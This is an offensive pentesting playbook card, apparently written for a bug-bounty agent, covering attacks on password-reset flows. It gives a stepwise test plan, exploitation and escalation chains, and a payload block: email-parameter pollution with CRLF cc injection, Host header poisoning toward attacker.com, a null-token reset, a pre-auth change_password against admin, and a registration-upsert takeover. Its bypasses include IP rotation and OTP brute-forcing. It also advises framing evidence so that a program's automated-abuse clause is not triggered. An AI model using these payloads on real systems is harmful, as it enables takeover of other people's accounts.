# Reset/Forgotten Password Bypass

`pentesting-web/reset-password.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/reset-password.md)

> Weaknesses in forgot-password/reset flows (token leakage, host poisoning, email-parameter pollution, predictable/reusable tokens, missing ownership binding) that let an attacker reset or take over arbitrary accounts.

## Fire when you see (fingerprints)
- /forgot-password, /resetPassword, /reset.php, /api/v1/account/forgot-password endpoints
- email= / password reset form taking email, token, userId, username, accountId params
- reset email containing link built from Host header; absolute URL in mail body
- API JSON response returning resetToken/tempToken/recoveryCode or tokenExpiry
- separate 'validate token' step then separate 'change password' step
- 4-digit (or shorter) OTP / recovery_code with per-session attempt counter
- UUIDv1 tokens; sequential or timestamp-derivable reset tokens
- action=change_password style dispatcher params; skipOldPwdCheck code paths
- registration endpoint that upserts on existing email


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* `newpassword` reset verb + forgot/validate/change steps on the `process=` dispatcher. *do:* GET `/en/?showLoginBox=true` to mint `ig-usid`; map forgot-request → (validate?) → `newpassword` confirm from JS/bundles. *expect:* a token-bearing reset flow + a password-set verb. *→* pass: P1 · fail: stop. floor: no OTP/token brute (automated abuse OOS); Mailgun (`email.n.`) is vendor-operated → minimal, non-destructive volume.
- [P0.2] controlled A + victim B (your mailboxes); proxy on; baseline a full legit reset on B (token shape, mail link, response bodies). `PHPSESSID` dies ~2–3 min — re-mint `ig-usid` per POST; `$.param` never omits a key, so hand-delete keys at the wire for null-token tests.

**P1 · Surface mapping**
- [P1.1] forgot-password request verb + the `newpassword` confirm (+ any separate validate step) — the core 2/3-step surface.
- [P1.2] "resend reset link" endpoint — often vulnerable where the first request is not (test both).
- [P1.3] reset-mail link construction — is the absolute URL built from `Host`/`X-Forwarded-Host`? (Mailgun delivers; CF fronts.)
- [P1.4] forgot-password JSON/GraphQL/websocket/verbose-error response, token format (randomness/UUIDv1/timestamp), and the `auto` remember-me (fingerprint: survives reset) — disclosure + predictability + session-persistence surface.

**P2 · Detection probes**
- [P2.1] *trigger:* token in reset URL. *do:* request reset on A, open the link, DO NOT reset, browse to a 3rd-party site with proxy on, inspect Referer. *expect:* token leaks in Referer. *→* pass: P3.
- [P2.2] *trigger:* mail link built from Host. *do:* set `Host`/`X-Forwarded-Host`/`Forwarded`/`X-Host`/`X-Original-Host: attacker` on the forgot request AND on resend (see Payloads). *expect:* mail link host = attacker (`https://attacker/...?token=...`). *→* pass: P3. Note: SSO redirect enforces an exact-host allowlist (known-exhausted) — the reset-mail path may differ, test it specifically.
- [P2.3] *trigger:* email param on the forgot verb. *do:* add a second recipient via array / `cc:` / `bcc:` / separator / content-type x-form→JSON late-split (see Payloads). *expect:* attacker receives B's reset mail. *→* pass: P3.
- [P2.4] *trigger:* token-generated check at confirm. *do:* at `newpassword` send token as null / "" / "null" / **key hand-deleted at the wire** + B's identifier + new password (see Payloads). *expect:* empty/absent-token reset accepted = missing "token was generated" check. *→* pass: P3.
- [P2.5] *trigger:* API returns token. *do:* inspect the forgot-password response + any polling/debug/GraphQL for `resetToken`/`tempToken`/`recoveryCode`. *expect:* token value in body = ATO without mailbox. *→* pass: P3.
- [P2.6] *trigger:* token randomness. *do:* request several resets in parallel (low volume) and diff tokens in Burp Sequencer for reuse / increment / timestamp / UUIDv1. *expect:* non-random/reusable/predictable = forgeable token. *→* pass: P3. floor: a handful of requests, not a brute run.

**P3 · Confirmation**
- [P3.1] *do:* deterministic confirm on controlled B — baseline (legit reset mail to B) vs one-changed-variable (Host poisoned OR email-param added OR null-token OR API-leaked token, whichever passed P2). *expect:* B's reset token reaches attacker, or B's password is set without B's token = reset-control confirmed. *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] redeem: use the leaked/poisoned/forged token at `newpassword` → set B's password → log in as B. *expect:* full session as controlled B. floor: B is yours — one login, stop.
- [P4.2] pre-auth change: probe the `validate_password`/`newpassword` dispatcher for a skipOldPwdCheck / `action=change_password`-style path that sets B's password with no token/old-pwd (see Payloads). *expect:* arbitrary-account password set pre-auth. floor: controlled B only.

**P5 · Escalation & chaining**
- [P5.1] ride to ceiling + chains: chain **session-not-invalidated** — fingerprint confirms `auto` remember-me SURVIVES reset → after resetting B, show B's pre-existing `auto` session still live (retained access). Pivots: → `registration-vulnerabilities.md` (registration-upsert as reset: POST signup verb with `B.email`+new password = pre-auth ATO); → `account-takeover.md`; → `race-condition.md` (parallel same-token reuse → two passwords; 2-request race only, no flood); → `uuid-insecurities.md` if UUIDv1 tokens. **Skip the `user_id`↔`hash` token-confusion rung — refuted/exhausted on this target; do not re-fire.**

**P6 · Validation (8-gate) & evidence**
- [P6.1] evidence: baseline reset vs modified request, the single changed variable (Host / email-param / token), raw req/resp, before/after login as B, HAR + video (program prefers video). Run 8-gate. Severity = demonstrated controlled-B ATO ceiling (High/Crit per CVSS). Frame the PoC as manual + low-volume; never attach brute-force-looking logs (pre-empt the automated-abuse OOS clause).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and memory. Carry forward the `user_id`↔`hash` refutation and any Host-allowlist block so the next session doesn't re-fire them. Refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** clean-context validator replays the stored flaw against the operator's OWN victim mailbox/account B and observes controlled-B takeover — EITHER B's reset token/link is delivered to an attacker-controlled sink (poisoned host, cc/bcc/second recipient) and redeems, OR B's password is set with no valid B-token (null/absent token, skipOldPwdCheck `change_password`, registration-upsert) — THEN the resulting credential authenticates to a B-only protected resource. Baseline = an unmodified reset for B that routes the token only to B; the SINGLE changed variable (Host header / extra email param / token field / identifier) is what flips it. Include a logged-out negative control: the authenticated-as-B check with no session must be denied.
- **Success shapes:** reset token in `Referer` to a 3rd-party origin · absolute link host = attacker via `Host`/`X-Forwarded-Host`/`Forwarded`/`X-Host`/`X-Original-Host` (test first request AND "resend") · second recipient via `email=a&email=b` / `email[]=` / JSON array / `cc:`/`bcc:` CRLF / comma / x-form→JSON late split · `tempToken` as `null`/`""`/`"null"`/field-omitted accepted (missing "token-was-generated" check) · attacker's own valid token + victim identifier swapped (token validated but identifier selects the account) · `resetToken`/`tempToken`/`recoveryCode` disclosed in the forgot JSON / GraphQL / websocket / verbose error · predictable/UUIDv1/timestamp token · one-time token reused (race: two parallel `POST /reset`) · `action=change_password&user_name=<B>&confirm_new_password=` (skipOldPwdCheck, pre-auth) · registration-upsert overwriting B's password. A flow that binds the token server-side to the account and ignores client identifiers/headers is a true negative → refute.
- **Benign proof (floor):** victim B is YOUR mailbox/account — reset it once, log in once, revert; email-param/host tests use a research address; race burst = 2 requests, never a flood; manual + low-volume probes only, never attach brute-force/Intruder logs (pre-empt the automated-abuse OOS clause); never touch a third-party account.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: full ATO of controlled B (Critical) ONLY when B was actually taken over (token redeemed / password set / logged in as B); a token merely reaching a sink you control without a completed takeover is High. Chain `session-not-invalidated-on-reset` (the `auto` remember-me survives reset) only if demonstrated on B. Precondition (auth: none — pre-auth flow; prerequisites: victim email known) recorded separately.
- **Fallback:** clean deterministic oracle — takeover is directly observed (token-to-attacker-sink redemption OR B-password-set-without-B-token, then authenticate as B, with the logged-out negative control); no judge needed, as account ownership follows from whether B's session was obtained.

**Dedup:** per-input · key = the reset-flaw mechanism {referer-leak | host-poison | email-param-pollution | null-token | token-confusion | token-disclosure | predictable-token | race-reuse | skipOldPwdCheck | registration-upsert} × the normalised reset endpoint/flow — each mechanism is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Request reset, click link, DO NOT reset, browse to 3rd-party site with Burp on, inspect Referer for token
- Modify Host / X-Forwarded-Host / Forwarded / X-Host / X-Original-Host on reset request and check email link host
- Add second email param via &, %20, |, comma, %0a%0dcc:, %0a%0dbcc:, JSON array, email[]= array, nested object
- Request multiple reset links in parallel and diff tokens for reuse/increment/predictability (Burp Sequencer)
- Submit expired token at both UI validate step and JSON/API change step
- Open same reset link in two browsers / send two parallel POST /reset with same token different passwords (race)
- Keep your own valid token but swap email/userId/username to victim's
- Send tempToken as null, "", "null", or omit field entirely (missing token-generated check)
- Inspect forgot-password JSON / GraphQL / websocket / verbose errors for leaked token
- Brute-force token with IP-Rotator against rate limits


## Exploitation
- Referer token leak -> redeem victim's leaked reset token
- Host header poisoning -> token-bearing link routed through attacker domain (mail scanner may auto-fetch)
- Email parameter pollution -> reset mail delivered to attacker as cc/bcc/second recipient
- Direct credential change via API params (email+password change endpoint)
- Token prediction/brute-force (timestamp, userID, email, UUIDv1)
- Race/reuse of one-time token -> set two passwords or reuse supposedly single-use link
- Token+victim-identifier confusion -> token validated but victim id selects which account changes
- Token disclosure in API response -> ATO without mailbox access
- Missing 'token was generated' check -> null/empty token resets fresh accounts
- OTP rate-limit bypass by rotating session token then random-guessing 4-digit OTP
- skipOldPwdCheck pre-auth change_password dispatcher -> reset arbitrary account
- Registration-as-password-reset upsert -> pre-auth ATO on existing email


## Escalation
- Reset token leak/poison -> full account takeover
- Pre-auth change_password / registration upsert -> takeover of admin accounts
- Chain with session-not-invalidated-on-reset to retain victim's live sessions


## Bypasses
- Mail security scanners / preview services auto-fetch the attacker link (no victim click needed)
- Try poisoning on both first request and 'resend reset link' endpoint - often only one is vulnerable
- Change victim identifier only in the second (change-password) request when flow is two-step
- Content-type conversion x-www-form-urlencoded->JSON / multipart->JSON to trigger late recipient splitting
- Session rotation to reset per-session OTP attempt counter
- IP-Rotator to defeat IP-based rate limits on token brute-force


## Payloads
```
email=victim@email.com&email=attacker@email.com
email="victim@mail.tld%0a%0dcc:attacker@mail.tld"
{"email":["victim@mail.tld","attacker@mail.tld"]}
email[]=victim@mail.tld&email[]=attacker@mail.tld
Host: attacker.com / X-Forwarded-Host: attacker.com on POST /reset.php
{"user":{"email":"victim@example.com","tempToken":null,"password":"NewP@ssw0rd!"}}
action=change_password&user_name=admin&confirm_new_password=NewP@ssw0rd!
POST /doRegistrationEntries {"email":"victim@example.com","password":"New@12345"}
```


## Tools
- Burp Suite (intercept/repeater)
- Burp Sequencer (token randomness)
- Turbo Intruder (parallel issuance/reuse)
- guidtool (UUID analysis/generation)
- IP-Rotator
- gau / wayback (find more reset links)


## Notes
- CVE-2023-7028 (GitLab) referenced as email-parameter reset ATO
- Patch guidance: use $_SERVER['SERVER_NAME'] not HTTP_HOST; bind token to account server-side; invalidate sessions after change
- VTENEXT 25.02 skipOldPwdCheck chain and Flowise token-disclosure (GHSA-wgpv-6j63-x5ph) cited


## Related
- race-condition.md
- uuid-insecurities.md
- registration-vulnerabilities.md (password stored in recoverable format)
- account-takeover.md

